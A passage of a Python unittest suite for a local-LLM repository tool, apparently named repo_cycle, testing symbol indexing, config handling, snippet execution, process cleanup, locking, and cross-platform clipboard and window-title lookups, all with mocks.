        self.assertNotIn("!parse_error", repo_map)
        self.assertIn("bom_ok", repo_map)
        self.assertNotIn("\ufeff", ctx)
        self.assertIn("1: def bom_ok():", ctx)

        # Verify _git passes --no-optional-locks
        seen_cmds = []
        orig_run = r.subprocess.run

        class FakeRes:
            returncode = 0
            stdout = ""

        def fake_run(cmd, **_kw):
            seen_cmds.append(cmd)
            return FakeRes()

        r.subprocess.run = fake_run
        try:
            r._git(["status", "--porcelain"])
        finally:
            r.subprocess.run = orig_run
        self.assertEqual(seen_cmds[0][:2], ["git", "--no-optional-locks"])

    def test_scout_context_cancellation(self):
        res = r.scout_context("anything", self.repo, is_cancelled=lambda: True)
        self.assertTrue(res.get("cancelled"))
        self.assertFalse((self.repo / "inspect_ctx.txt").exists())

    def test_jsx_lexing_and_single_method_index(self):
        (self.repo / "Comp.jsx").write_text(
            "function C() {\n"
            "  return (<p>hi</p>);\n"
            "}\n"
            "function D() {\n"
            "  return (<Tag a={1} />);\n"
            "}\n"
            "function E() {\n"
            "  return 3;\n"
            "}\n",
            encoding="utf-8",
        )
        (self.repo / "cls.py").write_text(
            "class Worker:\n"
            "    def run_task(self):\n"
            "        return 1\n",
            encoding="utf-8",
        )
        _map, fidx = r.scan_repo(self.repo)
        jsx_syms = {n: sp for n, sp in fidx["Comp.jsx"]["symbols"]}
        self.assertEqual(jsx_syms["C"], (1, 3))
        self.assertEqual(jsx_syms["D"], (4, 6))
        self.assertEqual(jsx_syms["E"], (7, 9))

        # Same-line closing JSX tag followed by }
        (self.repo / "OneLine.jsx").write_text(
            "function C() { return (<p>hi</p>); }\n"
            "function D() { return 2; }\n",
            encoding="utf-8",
        )
        _map2, fidx2 = r.scan_repo(self.repo)
        ol_syms = {n: sp for n, sp in fidx2["OneLine.jsx"]["symbols"]}
        self.assertEqual(ol_syms["C"], (1, 1))
        self.assertEqual(ol_syms["D"], (2, 2))

        # Python method indexed once as Worker.run_task (no duplicate short entry), yet short lookup still resolves
        cls_names = [n for n, _ in fidx["cls.py"]["symbols"]]
        self.assertEqual(cls_names.count("Worker.run_task"), 1)
        self.assertEqual(cls_names.count("run_task"), 0)
        self.assertEqual(r._ranges_for_target({"symbol": "run_task"}, fidx["cls.py"]), [(2, 3)])

    def test_400_overflow_no_retry(self):
        # Verify HTTP 400 context overflow aborts immediately (1 attempt, not 3)
        import io, urllib.error
        attempts = []
        orig_post = r._post_json
        orig_model = r.CFG.get("model")

        def fake_post(url, payload, timeout=60.0):
            attempts.append(payload)
            raise urllib.error.HTTPError(
                url, 400, "Bad Request", {}, io.BytesIO(b'{"error":"Prompt exceeds maximum context length"}')
            )

        r._post_json = fake_post
        r.CFG["model"] = "test-model"
        try:
            with self.assertRaises(RuntimeError):
                r.call_local_llm("sys", "usr", json_mode=True)
        finally:
            r._post_json = orig_post
            r.CFG["model"] = orig_model
        self.assertEqual(len(attempts), 1)


class OfflineAndLLMControls(unittest.TestCase):
    def test_parse_lms_ps_json_and_scout_availability(self):
        import repo_cycle as _rc

        raw = json.dumps([
            {"identifier": "text-embedding-nomic", "modelKey": "nomic-embed"},
            {"identifier": "minicpm5-2b", "modelKey": "lmstudio-community/MiniCPM5-2B-Q8_0"},
        ])
        self.assertEqual(_rc.parse_lms_ps_json(raw, "minicpm5-2b"), ["minicpm5-2b"])
        self.assertEqual(_rc.parse_lms_ps_json(raw, "auto"), ["minicpm5-2b"])
        self.assertEqual(_rc.parse_lms_ps_json(raw, "other-model"), [])
        self.assertEqual(_rc.parse_lms_ps_json("not json", "auto"), [])

        self.assertFalse(_rc.is_scout_available(None))
        self.assertFalse(_rc.is_scout_available({"lms_path": None, "ready": True}))
        self.assertFalse(_rc.is_scout_available({"lms_path": "C:/lms.exe", "ready": False}))
        self.assertTrue(_rc.is_scout_available({"lms_path": "C:/lms.exe", "ready": True}))

    def test_set_llm_param_preserves_config_and_aborts_on_invalid_json(self):
        import repo_cycle as _rc

        orig_path = _rc.CONFIG_PATH
        orig_cfg = json.loads(json.dumps(_rc.CFG))
        with tempfile.TemporaryDirectory() as tmp:
            cfg_file = Path(tmp) / "config.json"
            cfg_file.write_text(
                json.dumps({"model": "minicpm5-2b", "llm_params": {"temperature": 0.7, "reasoning_effort": "none"}}),
                encoding="utf-8",
            )
            _rc.CONFIG_PATH = cfg_file
            _rc.CFG = json.loads(cfg_file.read_text(encoding="utf-8"))
            try:
                _rc.set_llm_param("reasoning_effort", "high")
                saved = json.loads(cfg_file.read_text(encoding="utf-8"))
                self.assertEqual(saved["model"], "minicpm5-2b")
                self.assertEqual(saved["llm_params"]["temperature"], 0.7)
                self.assertEqual(saved["llm_params"]["reasoning_effort"], "high")
                self.assertEqual(_rc.CFG["llm_params"]["reasoning_effort"], "high")

                cfg_file.write_text("{broken json", encoding="utf-8")
                with self.assertRaises(ValueError):
                    _rc.set_llm_param("reasoning_effort", "low")
                self.assertEqual(cfg_file.read_text(encoding="utf-8"), "{broken json")
            finally:
                _rc.CONFIG_PATH = orig_path
                _rc.CFG = orig_cfg

    def test_offline_fallback_plan_picks_patch_block(self):
        import repo_cycle as _rc

        blocks = [
            {"lang": "text", "code": "some notes"},
            {"lang": "python", "code": "print('hi')\n# __run.py"},
        ]
        plan = _rc._offline_fallback_plan(blocks)
        self.assertEqual(plan["block_index"], 1)
        self.assertEqual(plan["kind"], "patch")

    def test_has_output_error_and_ps_exit_code_propagation(self):
        import os, repo_cycle as _rc

        self.assertTrue(_rc.has_output_error("Traceback (most recent call last):\n  File x\nAssertionError: bad"))
        self.assertTrue(_rc.has_output_error("FAILED (failures=1)"))
        self.assertTrue(_rc.has_output_error("CategoryInfo : InvalidOperation"))
        self.assertFalse(_rc.has_output_error(
            "[stderr]\ntest_error_logger_records_refusal_reason ... ok\n---\nRan 1 test in 0.01s\n\nOK"
        ))

        if os.name == "nt":
            with tempfile.TemporaryDirectory() as tmp:
                ps_code = 'python -c "import sys; sys.exit(2)"\nif ($LASTEXITCODE -eq 0) { Write-Output "ok" }'
                rc, _, _ = _rc.run_snippet(ps_code, "powershell", Path(tmp), 20)
                self.assertEqual(rc, 2)

class CrossPlatformMacLinux(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = Path(self.tmp.name)
        self.addCleanup(self.tmp.cleanup)

    def test_platform_helpers_venv_python_and_lms(self):
        from unittest import mock

        with mock.patch.object(r, "IS_WIN", True):
            self.assertEqual(r.venv_python(self.repo), self.repo / ".venv" / "Scripts" / "python.exe")
            self.assertEqual(r.popen_group_kwargs(), {})

        with mock.patch.object(r, "IS_WIN", False):
            self.assertEqual(r.venv_python(self.repo), self.repo / ".venv" / "bin" / "python")
            self.assertEqual(r.popen_group_kwargs(), {"start_new_session": True})

        orig_exe = r.CFG.get("python_exe", "")
        orig_repo = r.REPO_DIR
        try:
            r.CFG["python_exe"] = ""
            r.REPO_DIR = self.repo
            venv_bin = self.repo / ".venv" / "bin" / "python"
            venv_bin.parent.mkdir(parents=True)
            venv_bin.write_text("", encoding="utf-8")
            with mock.patch.object(r, "IS_WIN", False):
                self.assertEqual(r.resolve_python(), str(venv_bin))
            venv_bin.unlink()

            looked_up = []

            def fake_which(name):
                looked_up.append(name)
                return "/usr/bin/python3" if name == "python3" else None

            with mock.patch.object(r, "IS_WIN", False), mock.patch.object(r.shutil, "which", side_effect=fake_which):
                self.assertEqual(r.resolve_python(), "/usr/bin/python3")
                self.assertEqual(looked_up[0], "python3")
        finally:
            r.CFG["python_exe"] = orig_exe
            r.REPO_DIR = orig_repo

        lms_bin = self.repo / ".lmstudio" / "bin" / "lms"
        lms_bin.parent.mkdir(parents=True)
        lms_bin.write_text("", encoding="utf-8")
        with (
            mock.patch.object(r, "LMS_NAME", "lms"),
            mock.patch.object(r.shutil, "which", return_value=None),
            mock.patch.object(Path, "home", return_value=self.repo),
        ):
            self.assertEqual(r.find_lms(), str(lms_bin))

    def test_work_area_win_mac_and_linux(self):
        from unittest import mock

        fb = (0, 0, 1920, 1080)
        with mock.patch.object(r, "user32", None):
            with mock.patch.object(r, "IS_WIN", False), mock.patch.object(r, "IS_MAC", True):
                self.assertEqual(r.work_area(fb), (0, 28, 1920, 990))
            with mock.patch.object(r, "IS_WIN", False), mock.patch.object(r, "IS_MAC", False):
                self.assertEqual(r.work_area(fb), (0, 32, 1920, 1032))
            with mock.patch.object(r, "IS_WIN", True), mock.patch.object(r, "IS_MAC", False):
                self.assertEqual(r.work_area(fb), fb)

    def test_clip_cmds_mac_wayland_x11_and_none(self):
        import os
        from unittest import mock

        with mock.patch.object(r, "IS_MAC", True):
            self.assertEqual(r._clip_cmds(), (["pbpaste"], ["pbcopy"]))

        with mock.patch.object(r, "IS_MAC", False):
            with mock.patch.dict(os.environ, {"WAYLAND_DISPLAY": "wayland-0"}, clear=False):
                with mock.patch.object(r, "_which", side_effect=lambda *ns: ns[0] if ns[0] in ("wl-paste", "wl-copy") else None):
                    self.assertEqual(r._clip_cmds(), (["wl-paste", "--no-newline"], ["wl-copy"]))

            with mock.patch.dict(os.environ, {"WAYLAND_DISPLAY": ""}, clear=False):
                with mock.patch.object(r, "_which", side_effect=lambda *ns: "xclip" if ns[0] == "xclip" else None):
                    self.assertEqual(
                        r._clip_cmds(),
                        (["xclip", "-selection", "clipboard", "-o"], ["xclip", "-selection", "clipboard", "-i"]),
                    )
                with mock.patch.object(r, "_which", side_effect=lambda *ns: "xsel" if ns[0] == "xsel" else None):
                    self.assertEqual(
                        r._clip_cmds(),
                        (["xsel", "--clipboard", "--output"], ["xsel", "--clipboard", "--input"]),
                    )
                with mock.patch.object(r, "_which", return_value=None):
                    self.assertEqual(r._clip_cmds(), (None, None))

    def test_posix_clipboard_external_tool_and_tk_fallback(self):
        from unittest import mock

        orig_read = r._CLIP_READ_CMD
        orig_write = r._CLIP_WRITE_CMD
        orig_res = r._CLIP_RESOLVED
        orig_owns = r._TK_OWNS_CLIP
        orig_root = r._TK_ROOT
        orig_state = dict(r._clip_state)
        try:
            r._CLIP_RESOLVED = True
            r._CLIP_READ_CMD = ["pbpaste"]
            r._CLIP_WRITE_CMD = ["pbcopy"]
            r._TK_OWNS_CLIP = False
            r._TK_ROOT = None
            r._clip_state.update({"text": None, "seq": 0})

            clip_mem = {"bytes": b""}
            seen_envs = []

            class Res:
                def __init__(self, rc, stdout=b""):
                    self.returncode = rc
                    self.stdout = stdout

            def fake_subproc_run(cmd, **kw):
                seen_envs.append(kw.get("env") or {})
                if cmd == ["pbcopy"]:
                    clip_mem["bytes"] = kw.get("input", b"")
                    return Res(0)
                if cmd == ["pbpaste"]:
                    return Res(0, clip_mem["bytes"])
                return Res(1)

            with mock.patch.object(r, "IS_WIN", False), mock.patch.object(r.subprocess, "run", side_effect=fake_subproc_run):
                self.assertTrue(r.set_clip_text("سلام Mac/Linux"))
                self.assertEqual(clip_mem["bytes"], "سلام Mac/Linux".encode("utf-8"))
                self.assertTrue(any(e.get("LC_ALL") == "en_US.UTF-8" for e in seen_envs))
                seq_after_set = r.get_clip_seq()
                self.assertEqual(r.get_clip_text(), "سلام Mac/Linux")
                self.assertEqual(r.get_clip_seq(), seq_after_set)

                clip_mem["bytes"] = b"external copy"
                self.assertEqual(r.get_clip_text(), "external copy")
                self.assertEqual(r.get_clip_seq(), seq_after_set + 1)

            with (
                mock.patch.object(r, "IS_WIN", False),
                mock.patch.object(r.subprocess, "run", return_value=Res(1)),
            ):
                self.assertEqual(r.get_clip_text(), "")
            with (
                mock.patch.object(r, "IS_WIN", False),
                mock.patch.object(r.subprocess, "run", side_effect=OSError("locked")),
            ):
                self.assertIsNone(r.get_clip_text())

            class FakeTk:
                def __init__(self):
                    self.val = ""

                def clipboard_get(self):
                    if not self.val:
                        raise RuntimeError("CLIPBOARD selection doesn't exist")
                    return self.val

                def clipboard_clear(self):
                    self.val = ""

                def clipboard_append(self, text):
                    self.val = text

                def update(self):
                    pass

            r._CLIP_READ_CMD = None
            r._CLIP_WRITE_CMD = None
            r._TK_ROOT = FakeTk()
            with mock.patch.object(r, "IS_WIN", False):
                self.assertEqual(r.get_clip_text(), "")
                self.assertTrue(r.set_clip_text("tk fallback"))
                self.assertTrue(r._TK_OWNS_CLIP)
                self.assertEqual(r.get_clip_text(), "tk fallback")
        finally:
            r._CLIP_READ_CMD = orig_read
            r._CLIP_WRITE_CMD = orig_write
            r._CLIP_RESOLVED = orig_res
            r._TK_OWNS_CLIP = orig_owns
            r._TK_ROOT = orig_root
            r._clip_state.update(orig_state)

    def test_foreground_title_mac_and_linux_backends(self):
        import os
        from unittest import mock

        with mock.patch.object(r, "IS_WIN", False), mock.patch.object(r, "IS_MAC", True):
            with mock.patch.object(r, "_run_text", return_value="AI Studio - Safari") as m_run:
                self.assertEqual(r.foreground_title(), "AI Studio - Safari")
                self.assertEqual(m_run.call_args[0][0][0], "osascript")

        with mock.patch.object(r, "IS_WIN", False), mock.patch.object(r, "IS_MAC", False):
            # xdotool activewindow, then getwindowfocus fallback
            with mock.patch.object(r, "_which", side_effect=lambda *ns: "xdotool" if ns[0] == "xdotool" else None):
                with mock.patch.object(r, "_run_text", side_effect=["", "Focused Term"]):
                    self.assertEqual(r.foreground_title(), "Focused Term")

            # xprop active window parsing (ignores 0x0, reads _NET_WM_NAME)
            with mock.patch.object(r, "_which", side_effect=lambda *ns: "xprop" if ns[0] == "xprop" else None):
                with mock.patch.object(r, "_run_text", return_value="_NET_ACTIVE_WINDOW(WINDOW): window id # 0x0"):
                    self.assertEqual(r.foreground_title(), "")
                with mock.patch.object(
                    r,
                    "_run_text",
                    side_effect=[
                        "_NET_ACTIVE_WINDOW(WINDOW): window id # 0x2a00003",
                        '_NET_WM_NAME(UTF8_STRING) = "AI Studio"',
                    ],
                ):
                    self.assertEqual(r.foreground_title(), "AI Studio")

            # kdotool (KDE Wayland)
            with mock.patch.object(r, "_which", side_effect=lambda *ns: "kdotool" if ns[0] == "kdotool" else None):
                with mock.patch.object(r, "_run_text", return_value="KDE Window"):
                    self.assertEqual(r.foreground_title(), "KDE Window")

            # Sway IPC tree (including floating_nodes)
            sway_tree = json.dumps({
                "nodes": [{"focused": False, "nodes": []}],
                "floating_nodes": [{"focused": True, "name": "Sway Floating"}],
            })
            with (
                mock.patch.dict(os.environ, {"SWAYSOCK": "/tmp/sway.sock"}, clear=False),
                mock.patch.object(r, "_which", side_effect=lambda *ns: "swaymsg" if ns[0] == "swaymsg" else None),
                mock.patch.object(r, "_run_text", return_value=sway_tree),
            ):
                self.assertEqual(r.foreground_title(), "Sway Floating")

            # Hyprland activewindow JSON
            with (
                mock.patch.dict(os.environ, {"SWAYSOCK": "", "HYPRLAND_INSTANCE_SIGNATURE": "sig1"}, clear=False),
                mock.patch.object(r, "_which", side_effect=lambda *ns: "hyprctl" if ns[0] == "hyprctl" else None),
                mock.patch.object(r, "_run_text", return_value='{"title": "Hypr Term"}'),
            ):
                self.assertEqual(r.foreground_title(), "Hypr Term")

            # Wayland without supported query tool degrades gracefully to ""
            with (
                mock.patch.dict(os.environ, {"SWAYSOCK": "", "HYPRLAND_INSTANCE_SIGNATURE": ""}, clear=False),
                mock.patch.object(r, "_which", return_value=None),
            ):
                self.assertEqual(r.foreground_title(), "")

    def test_posix_run_snippet_sh_pwsh_and_kill_tree(self):
        import io
        import os
        import signal
        from unittest import mock

        seen = []

        class FakeProc:
            def __init__(self, cmd, **_kw):
                script_p = Path(cmd[-1])
                seen.append((cmd, script_p.name, script_p.read_text(encoding="utf-8"), _kw))
                self.pid = 4321
                self.returncode = 0
                self.stdout = io.StringIO("ok\n")
                self.stderr = io.StringIO("")

            def poll(self):
                return self.returncode

            def wait(self, timeout=None):
                return self.returncode

        with (
            mock.patch.object(r, "IS_WIN", False),
            mock.patch.object(r.subprocess, "Popen", side_effect=FakeProc),
            mock.patch.object(r.shutil, "which", side_effect=lambda n: "/bin/bash" if n == "bash" else None),
        ):
            rc, out, _ = r.run_snippet("echo hi\r\nls\r\n", "powershell", self.repo, 10)
            self.assertEqual(rc, 0)
            self.assertEqual(out, "ok")
            cmd, fname, body, kw = seen[-1]
            self.assertEqual(cmd[0], "/bin/bash")
            self.assertEqual(fname, "snippet.sh")
            self.assertNotIn("\r", body)
            self.assertTrue(kw.get("start_new_session"))

        with (
            mock.patch.object(r, "IS_WIN", False),
            mock.patch.object(r.subprocess, "Popen", side_effect=FakeProc),
            mock.patch.object(r.shutil, "which", side_effect=lambda n: "/usr/bin/pwsh" if n == "pwsh" else None),
        ):
            r.run_snippet("$x = 1\nWrite-Host $x", "powershell", self.repo, 10)
            cmd, fname, _body, _kw = seen[-1]
            self.assertEqual(cmd[:3], ["/usr/bin/pwsh", "-NoProfile", "-File"])
            self.assertEqual(fname, "snippet.ps1")

        # POSIX kill_tree uses killpg when child is in its own session, proc.kill() otherwise
        class KillProc:
            def __init__(self):
                self.pid = 9999
                self.killed = False

            def poll(self):
                return None

            def wait(self, timeout=None):
                raise r.subprocess.TimeoutExpired("cmd", timeout)

            def kill(self):
                self.killed = True

        kp = KillProc()
        sigkill = getattr(signal, "SIGKILL", 9)
        with (
            mock.patch.object(r, "IS_WIN", False),
            mock.patch.object(os, "getpgid", return_value=9999, create=True),
            mock.patch.object(os, "getpgrp", return_value=1111, create=True),
            mock.patch.object(os, "killpg", create=True) as m_killpg,
            mock.patch.object(signal, "SIGKILL", sigkill, create=True),
        ):
            r.kill_tree(kp)
            self.assertEqual(m_killpg.call_args_list[0][0], (9999, signal.SIGTERM))
            self.assertEqual(m_killpg.call_args_list[1][0], (9999, sigkill))

        kp2 = KillProc()
        with (
            mock.patch.object(r, "IS_WIN", False),
            mock.patch.object(os, "getpgid", return_value=1111, create=True),
            mock.patch.object(os, "getpgrp", return_value=1111, create=True),
            mock.patch.object(os, "killpg", create=True) as m_killpg2,
        ):
            r.kill_tree(kp2)
            self.assertTrue(kp2.killed)
            m_killpg2.assert_not_called()

    def test_posix_acquire_single_instance(self):
        import os
        import types
        from unittest import mock

        orig_fh = r._LOCK_FH
        fake_fcntl = types.SimpleNamespace(LOCK_EX=2, LOCK_NB=4, flock=lambda _fh, _op: None)
        try:
            r._LOCK_FH = None
            with (
                mock.patch.object(r, "IS_WIN", False),
                mock.patch.object(r.tempfile, "gettempdir", return_value=str(self.repo)),
                mock.patch.object(os, "getuid", return_value=1000, create=True),
                mock.patch.dict(sys.modules, {"fcntl": fake_fcntl}),
            ):
                self.assertTrue(r.acquire_single_instance())
                self.assertTrue((self.repo / "repocycle-1000.lock").is_file())
            if r._LOCK_FH:
                r._LOCK_FH.close()
                r._LOCK_FH = None

            def busy_flock(_fh, _op):
                raise BlockingIOError("already locked")

            fake_fcntl.flock = busy_flock
            with (
                mock.patch.object(r, "IS_WIN", False),
                mock.patch.object(r.tempfile, "gettempdir", return_value=str(self.repo)),
                mock.patch.object(os, "getuid", return_value=1000, create=True),
                mock.patch.dict(sys.modules, {"fcntl": fake_fcntl}),
            ):
                self.assertFalse(r.acquire_single_instance())
        finally:
            if r._LOCK_FH and r._LOCK_FH is not orig_fh:
                try:
                    r._LOCK_FH.close()
                except OSError:
                    pass
            r._LOCK_FH = orig_fh


if __name__ == "__main__":
    unittest.main(verbosity=1)